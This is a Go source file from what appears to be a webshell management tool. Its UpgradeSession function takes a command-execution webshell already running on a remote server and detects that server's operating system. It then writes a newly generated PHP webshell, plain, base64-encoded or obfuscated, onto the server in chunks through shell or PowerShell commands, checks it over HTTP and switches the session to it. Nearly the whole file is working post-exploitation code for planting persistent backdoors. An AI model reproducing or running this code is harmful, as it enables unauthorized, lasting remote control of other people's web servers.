package api

import (
	"crypto/rand"
	"encoding/base64"
	"errors"
	"fmt"
	"net/url"
	"path"
	"regexp"
	"strconv"
	"strings"
	"time"

	"logos/internal/generator"
	"logos/internal/model"
)

var upgradeFileRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$`)

func randomPassword(n int) (string, error) {
	const alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789"
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	out := make([]byte, n)
	for i := range buf {
		out[i] = alphabet[int(buf[i])%len(alphabet)]
	}
	return string(out), nil
}

func shellSingleQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func powershellQuote(s string) string {
	return strings.ReplaceAll(s, "'", "''")
}

func joinTargetDir(dir, name, osName string) string {
	dir = strings.TrimSpace(dir)
	if dir == "" || dir == "." {
		if osName == "windows" {
			return name
		}
		return "./" + name
	}
	if osName == "windows" {
		return strings.TrimRight(dir, `\/`) + `\` + name
	}
	if dir == "/" {
		return "/" + name
	}
	return strings.TrimRight(dir, "/") + "/" + name
}

func parseLeadingInt(s string) (int64, error) {
	fields := strings.Fields(strings.TrimSpace(s))
	if len(fields) == 0 {
		return 0, errors.New("空输出")
	}
	return strconv.ParseInt(fields[0], 10, 64)
}

func deriveUpgradeURL(currentURL, fileName string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(currentURL))
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return "", fmt.Errorf("原会话 URL %q 无效，无法推导新 Shell 地址", currentURL)
	}
	p := u.Path
	if p == "" {
		p = "/"
	}
	dir := path.Dir(p)
	newPath := path.Join(dir, fileName)
	if !strings.HasPrefix(newPath, "/") {
		newPath = "/" + newPath
	}
	u.Path = newPath
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

// UpgradeSession deploys a richer PHP shell through a command-only session
// (cmd_get / cmd_post), verifies it over HTTP and switches the existing
// session in place. Every write is followed by a size read-back and an HTTP
// handshake; failures clean temporary files and leave the session unchanged.
func (c *Core) UpgradeSession(req model.UpgradeSessionRequest) (model.UpgradeResult, error) {
	sess, err := c.getSession(strings.TrimSpace(req.SessionID))
	if err != nil {
		return model.UpgradeResult{}, err
	}
	if sess.Kind != "webshell" {
		return model.UpgradeResult{}, errors.New("仅 webshell 会话支持升级 Shell")
	}
	if sess.Payload != "cmd_get" && sess.Payload != "cmd_post" {
		return model.UpgradeResult{}, fmt.Errorf("仅 cmd_get / cmd_post 命令执行壳支持升级（当前 payload: %s）", sess.Payload)
	}
	target := strings.ToLower(strings.TrimSpace(req.Target))
	if target == "" {
		target = "logos"
	}
	switch target {
	case "logos", "mini_raw", "mini_base64", "mini_obf":
	default:
		return model.UpgradeResult{}, fmt.Errorf("不支持的升级目标 %q（可选 logos / mini_raw / mini_base64 / mini_obf）", req.Target)
	}

	res := model.UpgradeResult{Session: sess, Steps: []model.UpgradeStep{}}
	steps := res.Steps
	addStep := func(stage, title string, ok bool, detail string, start time.Time) {
		step := model.UpgradeStep{
			Stage: stage, Title: title, Detail: detail, OK: ok, LatencyMs: time.Since(start).Milliseconds(),
		}
		steps = append(steps, step)
		c.emit("session", "upgrade-step", title, ok, map[string]any{
			"sessionId": sess.ID,
			"step":      step,
		})
	}

	var (
		osName       string
		dir          string
		fileName     string
		passwordUsed string
		filePath     string
		tempPath     string
		written      bool
	)

	const cmdTimeout = 30 * time.Second
	run := func(command string) (string, error) {
		cl, ctx, cancel, cerr := c.newPayloadClient(sess, cmdTimeout)
		if cerr != nil {
			return "", cerr
		}
		defer cancel()
		r, xerr := cl.Exec(ctx, command)
		if xerr != nil {
			return "", xerr
		}
		return r.Stdout, nil
	}

	cleanup := func() string {
		if osName == "" || filePath == "" {
			return ""
		}
		var cmd string
		if osName == "windows" {
			paths := []string{}
			if tempPath != "" {
				paths = append(paths, `'`+powershellQuote(tempPath)+`'`)
			}
			paths = append(paths, `'`+powershellQuote(filePath)+`'`)
			cmd = `powershell -NoP -Command "Remove-Item -LiteralPath ` + strings.Join(paths, ",") + ` -Force -ErrorAction SilentlyContinue"`
		} else {
			args := []string{}
			if tempPath != "" {
				args = append(args, shellSingleQuote(tempPath))
			}
			args = append(args, shellSingleQuote(filePath))
			cmd = "rm -f -- " + strings.Join(args, " ")
		}
		if _, cerr := run(cmd); cerr != nil {
			return "清理命令执行失败: " + cerr.Error()
		}
		if written {
			return "已删除临时文件与未完成的新 Shell"
		}
		return "已清理临时文件"
	}

	fail := func(stage, title, detail string, start time.Time) (model.UpgradeResult, error) {
		addStep(stage, title, false, detail, start)
		if filePath != "" {
			cstart := time.Now()
			cd := cleanup()
			if cd != "" {
				addStep("cleanup", "清理临时文件", true, cd, cstart)
			}
		}
		res.OK = false
		res.Session = sess
		res.Steps = steps
		res.Message = title + "：" + detail
		c.auditEvent("human", "session.upgrade", sess.ID, fmt.Sprintf("%s 升级 %s → %s 失败：%s", sess.Name, sess.Payload, target, res.Message), false, nil)
		c.emit("session", "upgrade", fmt.Sprintf("%s 升级失败：%s", sess.Name, res.Message), false, map[string]any{
			"sessionId": sess.ID,
			"target":    target,
		})
		return res, nil
	}

	// 1) command channel probe
	start := time.Now()
	nonce := "LGS_" + randomHex(5)
	out, err := run("echo " + nonce)
	if err != nil {
		return fail("probe", "探测命令通道", err.Error(), start)
	}
	if !strings.Contains(out, nonce) {
		return fail("probe", "探测命令通道", "命令输出未回显 nonce，响应: "+truncateRunes(strings.TrimSpace(out), 120), start)
	}
	addStep("probe", "探测命令通道", true, fmt.Sprintf("echo → nonce 回显 · %d ms", time.Since(start).Milliseconds()), start)

	// 2) target environment
	start = time.Now()
	osOut, err := run("uname -s 2>/dev/null || echo Windows")
	if err != nil {
		return fail("env", "探测目标环境", err.Error(), start)
	}
	low := strings.ToLower(osOut)
	switch {
	case strings.Contains(low, "linux"), strings.Contains(low, "darwin"), strings.Contains(low, "bsd"):
		osName = "linux"
	case strings.Contains(low, "windows"), strings.Contains(low, "mingw"), strings.Contains(low, "msys"):
		osName = "windows"
	default:
		return fail("env", "探测目标环境", "无法识别目标系统: "+truncateRunes(strings.TrimSpace(osOut), 80), start)
	}
	cwdCmd := "pwd"
	if osName == "windows" {
		cwdCmd = "cd"
	}
	cwdOut, err := run(cwdCmd)
	if err != nil {
		return fail("env", "探测目标环境", err.Error(), start)
	}
	cwd := strings.TrimSpace(firstLine(cwdOut))
	if cwd == "" {
		cwd = "."
	}
	dir = strings.TrimSpace(req.TargetDir)
	if dir == "" {
		dir = cwd
	}
	addStep("env", "探测目标环境", true, fmt.Sprintf("uname -s → %s · %s → %s", map[string]string{"linux": "Linux", "windows": "Windows"}[osName], cwdCmd, cwd), start)

	// 3) filename + payload generation
	start = time.Now()
	fileName = strings.TrimSpace(req.Filename)
	if fileName == "" {
		suffix := "sh"
		if target == "logos" {
			suffix = "logos"
		}
		h := randomHex(3)
		if h == "" {
			return fail("generate", "生成 WebShell", "生成随机文件名失败", start)
		}
		fileName = suffix + "_" + h + ".php"
	} else {
		if !strings.HasSuffix(strings.ToLower(fileName), ".php") {
			fileName += ".php"
		}
		if !upgradeFileRe.MatchString(fileName) {
			return fail("generate", "生成 WebShell", "文件名无效：仅允许字母、数字、点、下划线和连字符，且不能包含路径", start)
		}
	}
	passwordUsed = strings.TrimSpace(req.Password)
	if target == "logos" {
		if passwordUsed == "" {
			passwordUsed, err = randomPassword(12)
			if err != nil {
				return fail("generate", "生成 WebShell", "生成随机密码失败: "+err.Error(), start)
			}
		}
		if len(passwordUsed) < 6 {
			return fail("generate", "生成 WebShell", "logos 目标密码长度至少 6 位", start)
		}
	} else {
		passwordUsed = ""
	}
	genKind := "mini"
	genEnc := "raw"
	switch target {
	case "logos":
		genKind = "logos"
		genEnc = "raw"
	case "mini_base64":
		genEnc = "base64"
	case "mini_obf":
		genEnc = "obf"
	}
	gen, err := generator.Generate(model.GenRequest{
		Lang: "php", Kind: genKind, Param: "lgs", Password: passwordUsed, Encode: genEnc, Minify: true,
	})
	if err != nil {
		return fail("generate", "生成 WebShell", err.Error(), start)
	}
	addStep("generate", "生成 "+fileName, true, fmt.Sprintf("%s · %d bytes · sha256 %s…", target, gen.Size, gen.SHA256[:minInt(12, len(gen.SHA256))]), start)

	// 4) write via command channel
	start = time.Now()
	filePath = joinTargetDir(dir, fileName, osName)
	// Refuse to overwrite an existing file.
	if osName == "windows" {
		chk := `powershell -NoP -Command "if(Test-Path -LiteralPath '` + powershellQuote(filePath) + `'){'EXISTS'}else{'MISSING'}"`
		out, err = run(chk)
		if err != nil {
			return fail("write", "分块写入目标", "检查目标文件失败: "+err.Error(), start)
		}
		if strings.Contains(out, "EXISTS") {
			return fail("write", "分块写入目标", "目标文件已存在，拒绝覆盖: "+filePath, start)
		}
		parent := ""
		if i := strings.LastIndexAny(filePath, `\/`); i > 0 {
			parent = filePath[:i]
		} else if i == 0 {
			parent = filePath[:1]
		}
		if parent != "" {
			if _, err = run(`powershell -NoP -Command "New-Item -ItemType Directory -Force -Path '` + powershellQuote(parent) + `' | Out-Null"`); err != nil {
				return fail("write", "分块写入目标", "创建目标目录失败: "+err.Error(), start)
			}
		}
	} else {
		q := shellSingleQuote(filePath)
		chk := "if [ -e " + q + " ]; then echo EXISTS; else echo MISSING; fi"
		out, err = run(chk)
		if err != nil {
			return fail("write", "分块写入目标", "检查目标文件失败: "+err.Error(), start)
		}
		if strings.Contains(out, "EXISTS") {
			return fail("write", "分块写入目标", "目标文件已存在，拒绝覆盖: "+filePath, start)
		}
		if _, err = run("mkdir -p -- " + shellSingleQuote(dir) + " 2>/dev/null; true"); err != nil {
			return fail("write", "分块写入目标", "创建目标目录失败: "+err.Error(), start)
		}
		if out, err = run("command -v base64 >/dev/null 2>&1 && echo OK || echo NO"); err != nil {
			return fail("write", "分块写入目标", err.Error(), start)
		} else if !strings.Contains(out, "OK") {
			return fail("write", "分块写入目标", "目标缺少 base64 命令，无法经命令通道写入", start)
		}
	}

	b64 := base64.StdEncoding.EncodeToString([]byte(gen.Code))
	const chunkSize = 600
	chunks := 0
	if osName == "windows" {
		tempPath = filePath + ".lgsb64"
		first := true
		for len(b64) > 0 {
			n := chunkSize
			if len(b64) < n {
				n = len(b64)
			}
			ch := b64[:n]
			b64 = b64[n:]
			var cmd string
			if first {
				cmd = `powershell -NoP -Command "[IO.File]::WriteAllText('` + powershellQuote(tempPath) + `','` + ch + `')"`
				first = false
			} else {
				cmd = `powershell -NoP -Command "[IO.File]::AppendAllText('` + powershellQuote(tempPath) + `','` + ch + `')"`
			}
			if _, err = run(cmd); err != nil {
				return fail("write", "分块写入目标", fmt.Sprintf("第 %d 块写入失败: %v", chunks+1, err), start)
			}
			chunks++
		}
		if chunks == 0 {
			if _, err = run(`powershell -NoP -Command "[IO.File]::WriteAllText('` + powershellQuote(tempPath) + `','')"`); err != nil {
				return fail("write", "分块写入目标", err.Error(), start)
			}
		}
		decodeCmd := `powershell -NoP -Command "$b=[Convert]::FromBase64String([IO.File]::ReadAllText('` + powershellQuote(tempPath) + `')); [IO.File]::WriteAllBytes('` + powershellQuote(filePath) + `',$b); Remove-Item -LiteralPath '` + powershellQuote(tempPath) + `' -Force"`
		if _, err = run(decodeCmd); err != nil {
			return fail("write", "分块写入目标", "解码写入失败: "+err.Error(), start)
		}
	} else {
		tempPath = filePath + ".lgsb64"
		first := true
		for len(b64) > 0 {
			n := chunkSize
			if len(b64) < n {
				n = len(b64)
			}
			ch := b64[:n]
			b64 = b64[n:]
			redir := ">"
			if !first {
				redir = ">>"
			}
			first = false
			cmd := "printf '%s' '" + ch + "' " + redir + " " + shellSingleQuote(tempPath)
			if _, err = run(cmd); err != nil {
				return fail("write", "分块写入目标", fmt.Sprintf("第 %d 块写入失败: %v", chunks+1, err), start)
			}
			chunks++
		}
		if chunks == 0 {
			if _, err = run(": > " + shellSingleQuote(tempPath)); err != nil {
				return fail("write", "分块写入目标", err.Error(), start)
			}
		}
		decodeCmd := "base64 -d < " + shellSingleQuote(tempPath) + " > " + shellSingleQuote(filePath) + " 2>/dev/null; rm -f -- " + shellSingleQuote(tempPath)
		if _, err = run(decodeCmd); err != nil {
			return fail("write", "分块写入目标", "解码写入失败: "+err.Error(), start)
		}
	}
	written = true
	addStep("write", "分块写入目标", true, fmt.Sprintf("%s（%d 块）· 经命令通道", filePath, chunks), start)

	// 5) read-back size verification (cmdExec has no exit code, never trust HTTP 200 alone)
	start = time.Now()
	var sizeOut string
	if osName == "windows" {
		sizeOut, err = run(`powershell -NoP -Command "(Get-Item -LiteralPath '` + powershellQuote(filePath) + `').Length"`)
	} else {
		sizeOut, err = run("wc -c < " + shellSingleQuote(filePath))
	}
	if err != nil {
		return fail("verify", "回读校验", "读取文件大小失败: "+err.Error(), start)
	}
	sizeN, perr := parseLeadingInt(sizeOut)
	if perr != nil || sizeN != int64(gen.Size) || sizeN != int64(len(gen.Code)) {
		return fail("verify", "回读校验", fmt.Sprintf("文件长度不符：期望 %d bytes，目标回读 %q", len(gen.Code), truncateRunes(strings.TrimSpace(sizeOut), 80)), start)
	}
	addStep("verify", "回读校验", true, fmt.Sprintf("读取 %d bytes · 与生成内容一致", sizeN), start)

	// 6) HTTP handshake with the generated payload
	start = time.Now()
	newURL := strings.TrimSpace(req.TargetURL)
	if newURL != "" {
		u, uerr := url.Parse(newURL)
		if uerr != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return fail("verify", "HTTP 握手验证", "指定的新 Shell URL 无效（需要 http:// 或 https:// 地址）", start)
		}
	} else {
		newURL, err = deriveUpgradeURL(sess.URL, fileName)
		if err != nil {
			return fail("verify", "HTTP 握手验证", err.Error(), start)
		}
	}
	probeSess := sess
	probeSess.Payload = target
	probeSess.URL = newURL
	probeSess.Param = "lgs"
	probeSess.Password = passwordUsed
	probeSess.Encode = encodeForPayload(target)
	cl, ctx, cancel, cerr := c.newPayloadClient(probeSess, 20*time.Second)
	if cerr != nil {
		return fail("verify", "HTTP 握手验证", cerr.Error(), start)
	}
	tr, terr := cl.Test(ctx)
	cancel()
	if terr != nil || !tr.OK {
		msg := ""
		if terr != nil {
			msg = terr.Error()
		} else {
			msg = tr.Message
		}
		return fail("verify", "HTTP 握手验证", "新 Shell 不可用: "+truncateRunes(msg, 160), start)
	}
	addStep("verify", "HTTP 握手验证", true, tr.Message, start)

	// 7) switch the stored session in place
	start = time.Now()
	c.dataMu.Lock()
	cur, gerr := c.getSession(sess.ID)
	if gerr != nil {
		c.dataMu.Unlock()
		return fail("switch", "切换会话协议", gerr.Error(), start)
	}
	oldPayload := cur.Payload
	oldURL := cur.URL
	cur.Payload = target
	cur.URL = newURL
	cur.Param = "lgs"
	cur.Password = passwordUsed
	cur.Encode = encodeForPayload(target)
	cur.State = "online"
	if len(tr.Capabilities) > 0 {
		cur.Capabilities = append([]string(nil), tr.Capabilities...)
	} else {
		cur.Capabilities = []string{"exec", "file"}
	}
	if cur.Extra == nil {
		cur.Extra = map[string]string{}
	}
	cur.Extra["upgradedFrom"] = oldPayload
	cur.Extra["upgradedFromUrl"] = oldURL
	cur.Extra["upgradedAt"] = strconv.FormatInt(time.Now().Unix(), 10)
	delete(cur.Extra, "cmdBridge")
	delete(cur.Extra, "ttyWrapper")
	delete(cur.Extra, "ttyState")
	delete(cur.Extra, "ttyTechnique")
	cur.UpdatedAt = time.Now().UnixMilli()
	serr := c.putSession(cur)
	c.dataMu.Unlock()
	if serr != nil {
		return fail("switch", "切换会话协议", serr.Error(), start)
	}
	addStep("switch", "切换会话协议", true, fmt.Sprintf("%s → %s · 会话 ID 保持不变", oldPayload, target), start)

	res.OK = true
	res.Session = cur
	res.FileName = fileName
	res.URL = newURL
	res.Message = "升级成功"
	res.Steps = steps
	summary := fmt.Sprintf("%s 升级 %s → %s · %s", cur.Name, oldPayload, target, fileName)
	c.auditEvent("human", "session.upgrade", cur.ID, summary, true, nil)
	c.emit("session", "upgrade", summary, true, map[string]any{
		"sessionId": cur.ID,
		"payload":   target,
		"fileName":  fileName,
		"url":       newURL,
	})
	return res, nil
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}
